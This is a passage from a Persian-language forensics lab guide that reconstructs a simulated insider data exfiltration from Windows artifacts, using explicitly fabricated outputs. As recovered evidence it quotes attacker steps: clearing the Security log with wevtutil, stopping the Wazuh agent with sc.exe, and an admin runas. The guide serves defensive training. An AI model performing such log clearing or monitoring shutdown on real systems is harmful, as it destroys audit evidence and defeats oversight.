- ‏`ProductName = the curl executable` : نام محصول داخل PE. Amcache این مقدارها را با حروف کوچک ذخیره می‌کند، طبق آنچه دیده‌ام. نام فایل عوض شده، metadata ‏PE نه.
- ‏`FileKeyLastWriteTimestamp` : ‏09:03:42. یک ثانیه بعد از اجرای اول. ولی این زمان نوشتن key است. در گزارش : «Amcache فایل را در 09:03:42 ثبت کرد»، نه «اجرا شد».
- ‏`Size` و `Version` و `LinkDate` : همه با curl.exe خود Windows یکی‌اند. مقدارها ساختگی‌اند.

ارزش اصلی Amcache در این پرونده : فایل پاک شده، ولی SHA1 مانده. بدون Amcache نمی‌دانستی BonusCalc چه بود.
چرا Amcache را شاهد اجرا نمی‌گیری : Amcache با اسکن inventory و نصب هم پر می‌شود. این‌جا زمانش با اجرا جور است، ولی این تصادف خوب است، نه قاعده.

### 3.10 ‏Shimcache با AppCompatCacheParser

```powershell
C:\Tools\EZ\AppCompatCacheParser.exe -f "C:\Cases\INC-2027-002\work\WS01-triage-20270118T110540Z\C\Windows\System32\config\SYSTEM" --csv C:\Cases\INC-2027-002\parsed\AppCompatCache -t
```

‏`-t` ردیف‌ها را بر اساس زمان مرتب می‌کند. بدون آن، ترتیب همان ترتیب cache است، که خودش اطلاعات است.
خروجی console، ساختگی :

```text
Processing hive C:\Cases\...\C\Windows\System32\config\SYSTEM
Found 1024 cache entries for Windows10Creators in ControlSet001
Results saved to: C:\Cases\INC-2027-002\parsed\AppCompatCache
```

جست‌وجو برای `bonuscalc` در CSV : صفر ردیف.
درست همان دام بخش 2.1.

چرا؟ دو شاهد مستقل :
- ‏System.evtx ‏(بخش 3.12) : آخرین shutdown ‏2027-01-15 17:02:13، و boot ‏2027-01-18 08:20:41. Shimcache روی دیسک مال shutdown جمعه است.
- ‏snapshot از ماشین روشن گرفته شد. entry‌های امروز هنوز در حافظه‌ی kernel هستند.

برای دیدن نسخه‌ی امروز دو راه داری : حافظه در L2-03، یا یک shutdown ‏تمیز و collection دوم (بخش 10، افزوده‌ی 4). shutdown خودش evidence را عوض می‌کند. فقط بعد از گرفتن snapshot با حافظه.
نتیجه در گزارش : «Shimcache روی دیسک قبل از رویداد نوشته شده و درباره‌ی 18 ژانویه شاهد نیست.» نه «Shimcache اجرا را رد می‌کند».

### 3.11 ‏$MFT و USN journal با MFTECmd

```powershell
C:\Tools\EZ\MFTECmd.exe -f 'C:\Cases\INC-2027-002\work\WS01-triage-20270118T110540Z\C\$MFT' --csv C:\Cases\INC-2027-002\parsed\MFT --csvf MFT.csv
C:\Tools\EZ\MFTECmd.exe -f 'C:\Cases\INC-2027-002\work\WS01-triage-20270118T110540Z\C\$Extend\$J' -m 'C:\Cases\INC-2027-002\work\WS01-triage-20270118T110540Z\C\$MFT' --csv C:\Cases\INC-2027-002\parsed\MFT --csvf UsnJrnl_J.csv
```

در PowerShell مسیر `$MFT` را در single quote بگذار. در double quote، `$MFT` یک متغیر خالی می‌شود.
‏`-m` برای $J : ‏$MFT را می‌دهد تا مسیر کامل پوشه‌ی پدر هر رکورد USN را بسازد. بدون آن فقط نام فایل و شماره‌ی entry پدر را داری.

جست‌وجو در `MFT.csv` با Timeline Explorer یا PowerShell :

```powershell
Import-Csv C:\Cases\INC-2027-002\parsed\MFT\MFT.csv | Where-Object { $_.FileName -match 'bonus' } |
  Select-Object EntryNumber, InUse, ParentPath, FileName, FileSize, Created0x10, Created0x30, LastModified0x10, 'SI<FN', uSecZeros, ZoneIdContents | Format-List
```

نتیجه، ساختگی، دو رکورد از چهار :

```text
EntryNumber      : 184212
InUse            : False
ParentPath       : .\Users\m.ahmadi\Downloads\Q4_Bonus_Tool
FileName         : BonusCalc.exe
FileSize         : 612352
Created0x10      : 2027-01-18 08:50:12.4471930
Created0x30      : 2027-01-18 08:50:12.4471930
LastModified0x10 : 2026-10-14 05:22:18.0000000
SI<FN            : False
uSecZeros        : True
ZoneIdContents   : [ZoneTransfer] ZoneId=3 ReferrerUrl=C:\Users\m.ahmadi\Downloads\Q4_Bonus_Tool.zip

EntryNumber      : 183977
InUse            : True
ParentPath       : .\Users\m.ahmadi\Documents\Finance
FileName         : Q4_Bonus_2026.xlsx
FileSize         : 48213
Created0x10      : 2027-01-17 15:41:06.1182044
...
```

فیلد به فیلد :
- ‏`InUse : False` : فایل پاک شده، ولی record هنوز در $MFT است. نام، مسیر، اندازه و زمان‌ها هنوز خواناست.
- ‏`Created0x10` و `Created0x30` برابر : ساخت فایل در 08:50:12. زمان extract.
- ‏`LastModified0x10` در اکتبر 2026، یعنی قبل از Created : زمان داخل ZIP. همان زمان build curl.exe. این timestomp نیست (بخش 2.4).
- ‏`uSecZeros : True` : کسر ثانیه صفر. به‌خاطر ZIP. باز هم timestomp نیست.
- ‏`SI<FN : False` : زمان SI قبل از FN نیست. نشانه‌ای از timestomp نیست.
- ‏`ZoneIdContents` : ‏Explorer هنگام extract، ‏Mark of the Web را از ZIP به فایل‌های داخلش منتقل کرد. `ReferrerUrl` مسیر ZIP است. این رفتار را برای Explorer ‏built-in می‌شناسم. ابزارهای extract دیگر ممکن است MotW را منتقل نکنند (بخش 10.4). ستون `ZoneIdContents` در خروجی واقعی چندخطی است. این‌جا با فاصله نشان داده شده.
- ‏`FileSize : 48213` برای فایل xlsx : دقیقا برابر `request_body_len` در Zeek. این یکی از قوی‌ترین پیوندهای پرونده است.

حالا USN. فیلتر روی نام‌های مرتبط :

```powershell
Import-Csv C:\Cases\INC-2027-002\parsed\MFT\UsnJrnl_J.csv |
  Where-Object { $_.Name -match 'bonus|Q4_|crdownload' -and $_.UpdateTimestamp -like '2027-01-18*' } |
  Select-Object UpdateTimestamp, Name, ParentPath, UpdateReasons, EntryNumber | Format-Table -AutoSize
```

نتیجه، ساختگی و کوتاه‌شده :

```text
UpdateTimestamp              Name                             ParentPath                                 UpdateReasons                     EntryNumber
2027-01-18 08:49:24.9013345  Unconfirmed 512338.crdownload    .\Users\m.ahmadi\Downloads                 FileCreate                        184207
2027-01-18 08:49:27.4410021  Unconfirmed 512338.crdownload    .\Users\m.ahmadi\Downloads                 RenameOldName                     184207
2027-01-18 08:49:27.4410021  Q4_Bonus_Tool.zip                .\Users\m.ahmadi\Downloads                 RenameNewName                     184207
2027-01-18 08:49:27.4528803  Q4_Bonus_Tool.zip                .\Users\m.ahmadi\Downloads                 NamedDataExtend|StreamChange      184207
2027-01-18 08:50:12.4471930  BonusCalc.exe                    .\Users\m.ahmadi\Downloads\Q4_Bonus_Tool   FileCreate                        184212
2027-01-18 09:03:51.2841207  BONUSCALC.EXE-4A6F1B2C.pf        .\Windows\Prefetch                         FileCreate                        184230
2027-01-18 09:06:01.7730458  BONUSCALC.EXE-4A6F1B2C.pf        .\Windows\Prefetch                         DataOverwrite|DataExtend|Close    184230
2027-01-18 09:08:05.1092276  BonusCalc.exe                    .\Users\m.ahmadi\Downloads\Q4_Bonus_Tool   FileDelete|Close                  184212
2027-01-18 09:08:05.1131540  Q4_Bonus_Tool.zip                .\Users\m.ahmadi\Downloads                 FileDelete|Close                  184207
```

هر خط چه می‌گوید :
- ‏`.crdownload` و دو rename : الگوی دانلود Edge و Chrome. فایل موقت با پسوند `.crdownload`، بعد rename به نام نهایی. این الگو را از مشاهده‌ی جامعه دارم، نام دقیق فایل موقت نسخه به نسخه فرق دارد.
- ‏`NamedDataExtend|StreamChange` : نوشتن stream ‏`Zone.Identifier`. یعنی MotW در 08:49:27 اضافه شد.
- ‏`FileCreate` فایل .pf در 09:03:51 : شاهد مستقل برای اولین اجرا. NTFS این زمان را نوشته، نه Prefetcher.
- ‏`FileDelete` در 09:08:05 : پاک شدن مستقیم. سطل بازیافت نیست، چون `del` از cmd به Recycle Bin نمی‌رود. فایل `$I` در `$Recycle.Bin` هم پیدا نمی‌شود.

چیزی که USN نمی‌گوید : چه کسی پاک کرد. USN حساب ندارد.
روی کلاینت پرکار، USN شاید فقط چند روز را نگه دارد. این پرونده چند ساعت بعد جمع شد. اگر دو هفته بعد بود، شاید این خط‌ها نبودند.

### 3.12 ‏event log با EvtxECmd

```powershell
C:\Tools\EZ\EvtxECmd.exe -d C:\Cases\INC-2027-002\work\WS01-triage-20270118T110540Z\C\Windows\System32\winevt\Logs --csv C:\Cases\INC-2027-002\parsed\Evtx --csvf evtx.csv
```

برای یک فایل `-f`. برای محدود کردن به چند ID ‏`--inc 104,1102,4624,4634,7036`. `--sync` ‏map‌ها را به‌روز می‌کند و اینترنت لازم دارد.
در Timeline Explorer ستون `EventId` و `Channel` را فیلتر کن.

ردیف‌های کلیدی، ساختگی :

| ‏TimeCreated | ‏Channel | ‏EventId | ‏UserName | ‏MapDescription و Payload |
|---|---|---|---|---|
| 2027-01-15 17:02:13 | System | 13 | – | ‏Kernel-General : سیستم‌عامل خاموش شد |
| 2027-01-18 08:20:41 | System | 12 | – | ‏Kernel-General : سیستم‌عامل شروع شد |
| 2027-01-18 08:31:22 | ‏TerminalServices-LocalSessionManager/Operational | 21 | ‏CORP\m.ahmadi | ‏session logon، Session ID 1، Source Address ‏LOCAL |
| 2027-01-18 08:58:11 | System | 7036 | – | ‏Service Control Manager : سرویس Wazuh به حالت stopped رفت |
| 2027-01-18 09:07:29 | System | 104 | ‏CORP\it.admin | ‏Eventlog : ‏log ‏Microsoft-Windows-Sysmon/Operational پاک شد |
| 2027-01-18 09:07:31 | Security | 1102 | ‏CORP\it.admin | ‏audit log پاک شد. SubjectLogonId ‏`0x6B2E91` |
| 2027-01-18 09:07:31 | ‏Sysmon/Operational | 1 | ‏CORP\it.admin | ‏Image ‏`C:\Windows\System32\wevtutil.exe`، CommandLine ‏`wevtutil cl Security`، LogonId ‏`0x6B2E91`، PID 6312 |
| 2027-01-18 09:08:41 | Security | 4634 | ‏CORP\it.admin | ‏logoff، LogonType 2، TargetLogonId ‏`0x6B2E91` |

این جدول را با دقت بخوان. سه نکته که junior از دست می‌دهد :

- ‏log پاک‌شده خالی نیست. بعد از پاک شدن، Windows ادامه می‌دهد به نوشتن. اولین Sysmon 1 در log تازه، خود دستور `wevtutil cl Security` است، با `User` و `LogonId`. مهاجم ترتیب را اشتباه رفت : اول Sysmon را پاک کرد، و پاک کردن Security در Sysmon تازه ثبت شد.
- ‏`SubjectLogonId 0x6B2E91` در 1102 دقیقا همان `TargetLogonId` در 4624 ساعت 08:57:24 در Wazuh است. یعنی session ای که با runas از session ‏`m.ahmadi` ساخته شد، همان session ای است که log را پاک کرد. دو منبع مستقل : SIEM قبل از کوری، دیسک بعد از آن.
- ‏log‌های دیگر پاک نشده‌اند. `TerminalServices-LocalSessionManager/Operational` فقط یک session تعاملی نشان می‌دهد : `m.ahmadi` روی کنسول، از 08:31. هیچ RDP. پس it.admin با session خودش پشت WS01 ننشسته بود. فقط از داخل session ‏`m.ahmadi`.

ثابت نمی‌کند : این‌که در 08:58 تا 09:07 ‏it.admin ‏session دیگری داشته یا نه، از Security قابل دیدن نیست. پاک شده. فقط می‌توانی بگویی شاهدی برایش نیست، و session‌های RDP و کنسول در log دیگر نیستند.
‏7036 کاربر ندارد. این‌که چه کسی Wazuh را متوقف کرد را از Prefetch ‏SC.EXE در 08:58:09 و BAM ‏(بخش 3.13) می‌سازی، نه از این event.

### 3.13 ‏registry : UserAssist، RunMRU و BAM

‏RECmd با batch file همه‌ی hive‌ها را یک‌جا می‌خواند :

```powershell
C:\Tools\EZ\RECmd\RECmd.exe --bn C:\Tools\EZ\RECmd\BatchExamples\Kroll_Batch.reb -d C:\Cases\INC-2027-002\work\WS01-triage-20270118T110540Z\C --csv C:\Cases\INC-2027-002\parsed\RECmd
```

‏`--bn` ‏batch file، `-d` پوشه‌ای که hive‌ها را در آن پیدا می‌کند، `--csv` خروجی.
‏hive‌های dirty با `.LOG1` و `.LOG2` کنارشان در حافظه اصلاح می‌شوند. در console پیامی شبیه «replaying transaction logs» می‌بینی.
برای دیدن یک key با چشم، Registry Explorer از همان مجموعه را باز کن.

‏UserAssist از `Users\m.ahmadi\NTUSER.DAT`، ساختگی :

| ‏ValueName (بعد از ROT13) | تعداد اجرا | آخرین اجرا | ‏focus |
|---|---|---|---|
| ‏`{374DE290-123F-4565-9164-39C4925E467B}\Q4_Bonus_Tool\BonusCalc.exe` | 1 | 2027-01-18 09:03:41 | ‏count 1، time 00:00:00.48 |
| ‏`Microsoft.Windows.Explorer` | 61 | 2027-01-18 08:50:15 | – |

‏`{374DE290-...}` یعنی پوشه‌ی Downloads کاربر.
‏`تعداد اجرا 1` : در session ‏`m.ahmadi`، Explorer یک بار این برنامه را اجرا کرد.
اجرای دوم، 09:05:51، این‌جا نیست. Explorer آن را اجرا نکرد. cmd کرد.
یک نکته : شمارش و قالب ستون‌ها در RECmd به plugin بستگی دارد. اگر ستون‌ها شکل دیگری داشت، Registry Explorer را باز کن.

‏RunMRU از همان NTUSER.DAT، key ‏`Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU` :

```text
LastWriteTimestamp : 2027-01-18 08:57:19
MRUList            : a...
a                  : runas /user:CORP\it.admin cmd\1
```

‏RunMRU دستورهایی است که در پنجره‌ی Run ‏(Win+R) تایپ شده. `\1` انتهای مقدار عادی است.
این خط در NTUSER.DAT ‏`m.ahmadi` است. یعنی در session او کسی runas را تایپ کرد. با Sysmon 1 ساعت 08:57:19 در Wazuh جور است.

‏BAM از SYSTEM، `ControlSet001\Services\bam\State\UserSettings` :

| ‏SID | حساب (از ProfileList) | مسیر | زمان |
|---|---|---|---|
| ‏`...-1142` | ‏m.ahmadi | ‏`\Device\HarddiskVolume3\Users\m.ahmadi\Downloads\Q4_Bonus_Tool\BonusCalc.exe` | 2027-01-18 09:03:42 |
| ‏`...-1151` | ‏it.admin | ‏`\Device\HarddiskVolume3\Windows\System32\sc.exe` | 2027-01-18 08:58:09 |
| ‏`...-1151` | ‏it.admin | ‏`\Device\HarddiskVolume3\Users\m.ahmadi\Downloads\Q4_Bonus_Tool\BonusCalc.exe` | 2027-01-18 09:05:52 |
| ‏`...-1151` | ‏it.admin | ‏`\Device\HarddiskVolume3\Windows\System32\wevtutil.exe` | 2027-01-18 09:07:31 |
| ‏`...-1151` | ‏it.admin | ‏`\Device\HarddiskVolume3\Windows\System32\cmd.exe` | 2027-01-18 09:08:41 |

این مهم‌ترین جدول پرونده برای سؤال «کدام حساب» است.
یک exe، دو SID، دو زمان :
- اجرای 09:03 زیر SID ‏`m.ahmadi`. با UserAssist و PCA جور است.
- اجرای 09:05 زیر SID ‏`it.admin`. با Prefetch، Zeek و SRUM جور است.
‏SID را با `SOFTWARE\Microsoft\Windows NT\CurrentVersion\ProfileList` به مسیر پروفایل و نام برگردان. SID ‏`...-1151` در این فصل ساختگی است.

محدودیت‌های BAM که باید در گزارش بیاوری :
- این‌که BAM همه‌ی برنامه‌های console را ثبت می‌کند یا نه، و زمانش شروع است یا پایان process، در منابع هم‌نظر نیست (بخش 10.4). این‌جا زمان cmd.exe ‏(09:08:41) با بسته شدنش جور است، نه با شروعش. همین نشان می‌دهد زمان BAM را «آخرین فعالیت» بنویسی، نه «شروع».
- ‏entry‌ها بعد از حدود یک هفته پاک می‌شوند.
- ‏BAM فقط آخرین زمان را دارد. اگر BonusCalc زیر it.admin سه بار اجرا شده بود، یک ردیف می‌دیدی.

### 3.14 ‏ShellBags، LNK و Jump List

```powershell
C:\Tools\EZ\SBECmd.exe -d C:\Cases\INC-2027-002\work\WS01-triage-20270118T110540Z\C\Users --csv C:\Cases\INC-2027-002\parsed\SBECmd
C:\Tools\EZ\LECmd.exe -d C:\Cases\INC-2027-002\work\WS01-triage-20270118T110540Z\C\Users --csv C:\Cases\INC-2027-002\parsed\LECmd -q
C:\Tools\EZ\JLECmd.exe -d C:\Cases\INC-2027-002\work\WS01-triage-20270118T110540Z\C\Users --csv C:\Cases\INC-2027-002\parsed\JLECmd -q
```

‏`-q` فقط نام فایل‌ها را در console نشان می‌دهد. سوییچ‌های SBECmd را برای نسخه‌ی 2026.11 تأیید نکرده‌ام. اگر خطا داد، `SBECmd.exe --help` را ببین.

‏ShellBags، از UsrClass.dat ‏`m.ahmadi`، ساختگی :

| ‏AbsolutePath | ‏ShellType | ‏FirstInteracted | ‏LastInteracted |
|---|---|---|---|
| ‏`Downloads\Q4_Bonus_Tool` | Directory | 2027-01-18 08:50:15 | 2027-01-18 09:03:38 |
| ‏`Documents\Finance` | Directory | 2026-12-15 09:12:40 | 2027-01-14 11:02:57 |

‏`m.ahmadi` پوشه‌ی Q4_Bonus_Tool را در Explorer دید، از 08:50 تا 09:03. 09:03:38 سه ثانیه قبل از دابل‌کلیک است.
پوشه‌ی Finance در 18 ژانویه در ShellBags تغییری ندارد. یعنی مسیر فایل xlsx در 09:05 تایپ شد، نه با Explorer باز شد.
این آخری را با احتیاط بنویس. «نبودن ShellBags» ثابت نمی‌کند پوشه دیده نشده. فقط با تصویر کلی جور است.

‏LNK در `Users\m.ahmadi\AppData\Roaming\Microsoft\Windows\Recent\`، ساختگی :

| ‏SourceFile | ‏SourceCreated | ‏SourceModified | ‏LocalPath | ‏TargetCreated |
|---|---|---|---|---|
| ‏`Q4_Bonus_Tool.zip.lnk` | 2027-01-18 08:49:58 | 2027-01-18 08:49:58 | ‏`C:\Users\m.ahmadi\Downloads\Q4_Bonus_Tool.zip` | 2027-01-18 08:49:24 |
| ‏`README.lnk` | 2027-01-18 08:50:40 | 2027-01-18 08:50:40 | ‏`C:\Users\m.ahmadi\Downloads\Q4_Bonus_Tool\README.txt` | 2027-01-18 08:50:12 |
| ‏`Q4_Bonus_Tool.lnk` | 2027-01-18 08:50:15 | 2027-01-18 09:03:38 | ‏`C:\Users\m.ahmadi\Downloads\Q4_Bonus_Tool` | 2027-01-18 08:50:12 |

‏`TargetCreated` زمان ساخت فایل هدف است، همان‌طور که LNK آن لحظه دیده. برای ZIP، ‏08:49:24 یعنی ساخت فایل `.crdownload`، که با USN جور است.
‏LNK برای ZIP پاک‌شده هنوز هست. LNK بعد از پاک شدن هدف می‌ماند.
برای `BonusCalc.exe` هیچ LNK ای نیست. طبیعی است. exe در Recent ‏LNK نمی‌سازد (بخش 2.7).

‏Jump List ‏Explorer ‏(`f01b4d95cf55d32a.automaticDestinations-ms`) همان پوشه را با زمان 09:03:38 دارد. Jump List برنامه‌ی Notepad فایل README.txt را دارد. شاهد تازه‌ای نیست، تأیید است.
‏AppID برنامه‌ی Notepad در Windows 11 به نسخه‌ی آن بستگی دارد. AppID را از خروجی JLECmd بخوان، از حافظه ننویس.

### 3.15 ‏PCA و SRUM

‏PCA، خروجی `L2-02-Invoke-EZParse.ps1` در `parsed\PCA\pca.csv`، ردیف مرتبط :

```text
SourceFile           Line TimeUtc                  Path
PcaAppLaunchDic.txt  187  2027-01-18 09:03:41.874  C:\Users\m.ahmadi\Downloads\Q4_Bonus_Tool\BonusCalc.exe
```

یک ردیف، نه دو. ‏PCA فقط اجرا از Explorer را می‌بیند.
زمان 09:03:41.874 : یک تحلیل جامعه می‌گوید PCA زمان را هنگام خروج process می‌نویسد، نه هنگام شروع. curl بدون آرگومان در کمتر از یک ثانیه بسته می‌شود، پس این‌جا فرقی نمی‌کند. برای برنامه‌ای که ساعت‌ها باز می‌ماند، فرق بزرگی است (بخش 10.4).
‏PCA حساب ندارد. فقط با UserAssist و BAM به `m.ahmadi` وصل می‌شود.

‏SRUM :

```powershell
C:\Tools\EZ\SrumECmd.exe -f C:\Cases\INC-2027-002\parsed\_work\sru\SRUDB.dat -r C:\Cases\INC-2027-002\work\WS01-triage-20270118T110540Z\C\Windows\System32\config\SOFTWARE --csv C:\Cases\INC-2027-002\parsed\SRUM
```

‏`-f` پایگاه، روی کپی کاری. `-r` ‏hive ‏SOFTWARE برای تبدیل SID به نام. فقط روی Windows اجرا می‌شود.
ردیف از `*_SrumECmd_NetworkUsages_Output.csv`، ساختگی :

| ‏Timestamp | ‏ExeInfo | ‏Sid | ‏UserName | ‏BytesSent | ‏BytesReceived |
|---|---|---|---|---|---|
| 2027-01-18 10:04:00 | ‏`\device\harddiskvolume3\users\m.ahmadi\downloads\q4_bonus_tool\bonuscalc.exe` | ‏`...-1151` | ‏it.admin | 49318 | 612 |

‏`Timestamp` ‏10:04 زمان ثبت بازه است، نه زمان اجرا. یعنی «در بازه‌ای که حدود 10:04 بسته شد».
‏`BytesSent 49318` : کمی بیشتر از 48213 بایت فایل. فرق، header‌های HTTP و TCP است.
‏`Sid ...-1151` : باز هم it.admin.
برای اجرای 09:03 زیر `m.ahmadi` ردیف شبکه‌ای نیست. آن اجرا ترافیک نداشت.
در lab خودت ممکن است این ردیف را اصلا نبینی. process زیر یک ثانیه زنده بود و این‌که SRUM چنین process ای را ثبت کند تضمینی نیست. اگر نبود، نبودنش هیچ چیز را رد نمی‌کند.

### 3.16 ساخت mini timeline

‏parsed را به SRV-LNX01 ببر و اسکریپت را اجرا کن :

```powershell
scp -r C:\Cases\INC-2027-002\parsed analyst@10.10.10.30:/cases/INC-2027-002/
```

```bash
python3 /root/l202/L2-02-merge-timeline.py /cases/INC-2027-002/parsed /cases/INC-2027-002/timeline-WS01-0820-1045.csv \
  --start 2027-01-18T08:20:00 --end 2027-01-18T10:45:00 \
  --keyword bonuscalc --keyword q4_bonus --keyword runas --keyword sc.exe --keyword wevtutil --keyword wazuh --keyword it.admin --host WS01
```

کجا : SRV-LNX01، Python 3، با کاربر `analyst`. پوشه‌ی `/cases` روی volume رمزشده است (L2-01).
پارامترها : پوشه‌ی parsed، فایل خروجی، بازه به UTC، کلمه‌های کلیدی تکرارشونده. ‏event‌های logon، پاک شدن log و session‌های LocalSessionManager در بازه همیشه نگه داشته می‌شوند، مگر `--no-logons`.
کلمه‌ی کلیدی را از جواب‌هایی که تا این‌جا گرفتی بساز، نه از حدس. `sc.exe` و `runas` از جدول Prefetch بخش 3.8 آمده‌اند.
خروجی :

```text
host WS01  window 2027-01-18T08:20:00 .. 2027-01-18T10:45:00  keywords ['bonuscalc', 'q4_bonus', 'runas', 'sc.exe', 'wevtutil', 'wazuh', 'it.admin']
input CSV files read: 31
  Prefetch       9 rows
  Amcache        1 rows
  Shimcache      0 rows
  MFT           11 rows
  UsnJrnl       14 rows
  EventLog      23 rows
  Registry      12 rows
  ShellBags      2 rows
  LNK            4 rows
  JumpList       1 rows
  SRUM           1 rows
  PCA            1 rows
written: /cases/INC-2027-002/timeline-WS01-0820-1045.csv (79 rows)
```

‏`Shimcache 0 rows` را دیدی. خطا نیست. همان بخش 3.10. هر source با صفر ردیف یک سؤال است، نه یک جواب.
فایل را به WS02 برگردان و در Timeline Explorer باز کن. ستون `Source` را به ناحیه‌ی group بکش، ستون `TimeMeaning` را کنار `TimeUtc` نگه دار، و ردیف‌هایی را که در گزارش می‌آیند tag کن.
خلاصه‌ی 79 ردیف، فقط ردیف‌هایی که به سؤال جواب می‌دهند. همه در 2027-01-18، به UTC :

| ‏TimeUtc | ‏Source | معنای زمان | چه می‌گوید |
|---|---|---|---|
| 08:31:22 | ‏EventLog | ‏event نوشته شد | ‏session کنسول `m.ahmadi` (LocalSessionManager 21) |
| 08:49:27 | ‏UsnJrnl | تغییر فایل | ‏ZIP ساخته شد، MotW اضافه شد |
| 08:50:12 | ‏MFT | ‏$SI و $FN ‏created | ‏BonusCalc.exe ساخته شد (extract) |
| 08:50:15 | ‏ShellBags | اولین تعامل | ‏`m.ahmadi` پوشه‌ی Q4_Bonus_Tool را دید |
| 08:57:19 | ‏Registry | ‏LastWrite کل key | ‏RunMRU : runas تایپ شد |
| 08:57:19 | ‏Prefetch | اجرا | ‏RUNAS.EXE |
| 08:58:09 | ‏Prefetch | اجرا | ‏SC.EXE |
| 08:58:09 | ‏Registry | زمان داخل value | ‏BAM ‏it.admin : sc.exe |
| 08:58:11 | ‏EventLog | ‏event نوشته شد | ‏7036 : سرویس Wazuh متوقف شد |
| 09:03:41 | ‏Prefetch | اجرا | ‏BONUSCALC.EXE، اجرای اول |
| 09:03:41 | ‏Registry | زمان داخل value | ‏UserAssist ‏m.ahmadi : BonusCalc.exe |
| 09:03:41 | ‏PCA | اجرا از Explorer | ‏BonusCalc.exe |
| 09:03:42 | ‏Amcache | ‏LastWrite ‏key، فقط وجود | ‏SHA1 برابر curl.exe |
| 09:03:42 | ‏Registry | زمان داخل value | ‏BAM ‏m.ahmadi : BonusCalc.exe |
| 09:03:51 | ‏UsnJrnl | تغییر فایل | ‏.pf ساخته شد |
| 09:05:51 | ‏Prefetch | اجرا | ‏BONUSCALC.EXE، اجرای دوم |
| 09:05:52 | ‏Registry | زمان داخل value | ‏BAM ‏it.admin : BonusCalc.exe |
| 09:07:29 | ‏EventLog | ‏event نوشته شد | ‏104 : ‏Sysmon پاک شد، it.admin |
| 09:07:31 | ‏EventLog | ‏event نوشته شد | ‏1102 : ‏Security پاک شد، it.admin، `0x6B2E91` |
| 09:08:05 | ‏UsnJrnl | تغییر فایل | ‏BonusCalc.exe و ZIP پاک شدند |
| 09:08:41 | ‏EventLog | ‏event نوشته شد | ‏4634 : ‏logoff ‏`0x6B2E91` |
| 10:04:00 | ‏SRUM | پایان بازه | ‏BonusCalc.exe زیر it.admin، 49318 بایت ارسال |

ستون «معنای زمان» را ببین. فقط ردیف‌هایی که «اجرا» یا «زمان داخل value» دارند، زمان اجرا را می‌دهند. بقیه زمینه‌اند.
ردیف Zeek ‏(09:05:52) و ردیف‌های Wazuh ‏(08:57:24) از این timeline نیستند. از E-001 و E-002 هستند. در گزارش کنار هم بیاورشان، با منبع جدا.

## 4. سناریوی عملی : ثابت کن BonusCalc.exe روی WS01 اجرا شد، کی، و با کدام حساب

### 4.1 صورت مسئله

ساعت 12:30، مسئول حقوقی مشتری (در lab، خودت در نقش مشتری) می‌نویسد :
«مدیر مالی می‌گوید فایل پاداش‌ها بیرون رفته. شما گفتید برنامه‌ای به نام BonusCalc.exe روی لپ‌تاپ خانم احمدی بوده. ما باید بدانیم : اجرا شد یا نه؟ کی؟ و آیا خود ایشان اجرا کرد؟ این جواب ممکن است در یک تصمیم انضباطی استفاده شود.»

این جمله‌ی آخر همه چیز را عوض می‌کند. جواب تو روی زندگی یک آدم اثر دارد.

### 4.2 الزامات

1. هر ادعا با شاهد مشخص، شماره‌ی evidence و نام فایل CSV.
2. هر ادعا با سطح اطمینان : بالا، متوسط، پایین. و دلیل آن سطح.
3. برای هر زمان، معنای آن زمان.
4. جدا کردن «حساب» از «آدم».
5. گفتن صریح چیزی که ثابت نشده.
6. جواب باید بدون SIEM هم بایستد. ‏SIEM ‏08:58 تا 09:30 را ندارد، و ممکن است وکیل طرف مقابل بپرسد «اگر SIEM شما کور بود، از کجا می‌دانید؟»
7. داده‌ی شخصی فقط به اندازه‌ی لازم. اسم فایل‌های شخصی دیگر کاربر در جواب نمی‌آید.

### 4.3 راه‌حل

روش : هر ادعا را جدا بنویس، شاهدهایش را با مکانیزم نوشتن مستقل بشمار، بعد سطح اطمینان بده.
قالب خالی همین جدول در `L2-02-execution-claims-template.md` است.

| # | ادعا | شاهد | مکانیزم‌های مستقل | اطمینان |
|---|---|---|---|---|
| C1 | فایل `C:\Users\m.ahmadi\Downloads\Q4_Bonus_Tool\BonusCalc.exe` از 08:50:12 تا 09:08:05 روی دیسک بود | ‏$MFT ‏entry 184212 ‏(InUse False)، USN ‏FileCreate و FileDelete، Amcache | ‏NTFS و Amcache : دو | بالا |
| C2 | این فایل همان curl.exe خود Windows است با نام دیگر | ‏Amcache ‏SHA1 برابر hash مرجع، ProductName ‏`the curl executable`، Zeek ‏UA ‏curl | ‏Amcache و شبکه : دو | بالا |
| C3 | دو بار اجرا شد، در حدود 09:03:41 و 09:05:51 | ‏Prefetch ‏(RunCount 2 و دو زمان)، USN ساخت .pf در 09:03:51، PCA و UserAssist برای 09:03:41، Zeek ‏PUT در 09:05:52 | ‏Prefetcher، NTFS، PcaSvc، Explorer، Zeek : پنج | بالا |
| C4 | اجرای اول از Explorer در session حساب `CORP\m.ahmadi` بود | ‏UserAssist در NTUSER.DAT او، BAM زیر SID ‏`...-1142`، PCA | ‏Explorer و kernel ‏BAM : دو | بالا برای حساب |
| C5 | اجرای دوم با token حساب `CORP\it.admin` بود و فایل `Q4_Bonus_2026.xlsx` ‏(48213 بایت) را به 10.10.99.5 فرستاد | ‏BAM و SRUM زیر SID ‏`...-1151`، نبودن در UserAssist و PCA، Prefetch ‏FilesLoaded، اندازه‌ی فایل در $MFT برابر `request_body_len` | ‏BAM، SRUM، Prefetcher، NTFS، Zeek | بالا برای حساب و ارسال |
| C6 | ‏session ‏it.admin ‏(`0x6B2E91`) با runas از داخل session ‏`m.ahmadi` ساخته شد و همان session ‏log‌ها را پاک کرد | ‏Wazuh : 4648 و 4624 با `seclogo` و Sysmon 1 ‏runas (E-002)؛ دیسک : RunMRU، 1102 با همان LogonId، Sysmon 1 بعد از پاک شدن | ‏SIEM و registry و event log : سه | بالا |
| C7 | اجرای دوم در همان session ‏`0x6B2E91` بود | استنتاج : تنها session شناخته‌شده‌ی it.admin، BAM فقط SID می‌دهد نه session | یک استنتاج | متوسط |
| C8 | ‏Wazuh در 08:58:09 با sc.exe با حساب it.admin متوقف شد | ‏Prefetch ‏SC.EXE، BAM زیر SID ‏it.admin، 7036 در 08:58:11، rule ‏506 در Wazuh | چهار | بالا |
| C9 | چه کسی پشت صفحه‌کلید بود | هیچ artifact دیسکی | – | ثابت نشده |

‏ATT&CK v20.1 برای این زنجیره :

| گام | ‏technique |
|---|---|
| استفاده از حساب دامنه‌ای مشترک | ‏T1078.002 Valid Accounts: Domain Accounts |
| متوقف کردن agent | ‏T1685، ‏sub-technique جانشین T1562.001 را تأیید نکرده‌ام |
| ‏curl با نام دیگر | ‏T1036.003 Rename Legitimate Utilities |
